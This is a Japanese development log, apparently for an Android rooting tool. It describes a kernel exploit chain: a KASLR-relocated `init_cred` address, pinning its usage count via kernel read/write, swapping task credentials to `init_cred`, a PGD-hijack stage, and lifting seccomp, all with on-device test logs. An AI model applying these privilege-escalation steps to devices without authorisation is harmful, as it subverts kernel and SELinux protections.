- プロファイルに `address.init_cred = 0xffffff800a22fcd0`（link-time、KASLRスライドで再配置）を追加。
- root化対象の子プロセスへ差し替える前に、`init_cred->usage` を読み取り（4）、カーネルR/Wで `0x40000000` に固定。
- `root_task_by_pid()` が `task->real_cred` / `task->cred` を16バイト一括で `init_cred` に書き換え、両方を読み戻し確認。
  pin/差し替え失敗時は従来のin-place credential patchへフォールバック。
- 実機検証：
  - ログ：`init_cred usage pinned 0x00000004 -> 0x40000000`、
    `pid <kbase> credentials swapped to init_cred`、`pid <B> credentials swapped to init_cred`
  - `getenforce=Enforcing`、`kp -c id` は `uid=0` / `u:r:magisk:s0`
  - `/data/adb/apd module list` 取得可、kbase子プロセス/B/apdが生存
  - `/data/adb/apd soft-reboot` 後もuptime継続・Enforcing・`kp`・各プロセス生存

### ステージラベルと安全な失敗方針（Sesame着想、2026-12-24）
- ステージログ：`kbase.prepare` / `kbase.mm_leak` / `kbase.pgd_hijack` / `kbase.leak`、
  `root.reclaim` / `root.krw` / `root.cred` / `root.apatch` / `root.restore`。
- `run_kbase_stage()` は成功=1、PGD前失敗=0、PGD後失敗=2 を返す。
  - PGD前失敗はBのkill/reap可。
  - PGD後失敗はBを絶対にkillせず、one-shot子が `GL_SLIDE_BAD` を送って自分とBを生かしたまま待機し、
    親はリトライせず `exit=8` を返す。アプリは「Reboot required」とforce-stop禁止を表示。
- reclaim保持の致命的失敗は `hold_reclaim()` を使い、
  `holding the reclaim in this helper; normal reboot required (do not force-stop)` を明示。
- アプリのウォッチドッグ：ヘルパー出力が180秒止まったら、killせず復旧警告をログ表示。
- 実機検証：ワンショット `exit=0`、ステージログ、`init_cred` 差し替え、Enforcing、`kp -c id` を確認。
  `/data/adb/apd soft-reboot` 後もuptime継続・Enforcing・`kp`・各プロセス生存。

### 実機検証（ステージ2完了）
- APatch Manager: `KernelPatch 0.13.9` を認識、rootプロセス正常終了を確認
  - KernelPatch LKMの `kp_commit_su()` が `TIF_SECCOMP` と `seccomp.mode` の両方を解除するよう修正
    （Managerのlibsu RootServerMainがsetgidでSIGSYSしていた問題を解消）
- APatchモジュール: APatch APK同梱のbusyboxをアプリ資産に追加して自動配置し、
  `GhostLock Test` モジュールのインストールとAPModule UI表示を確認
- 5回連続再起動テスト（各300秒滞在監視）: 5/5合格
  - 全回 `exit=0`、root/kernelpatch/oom=-1000確認、滞在中の再起動なし
  - 結果: `xz3/stability-results-20261221-230912.log`
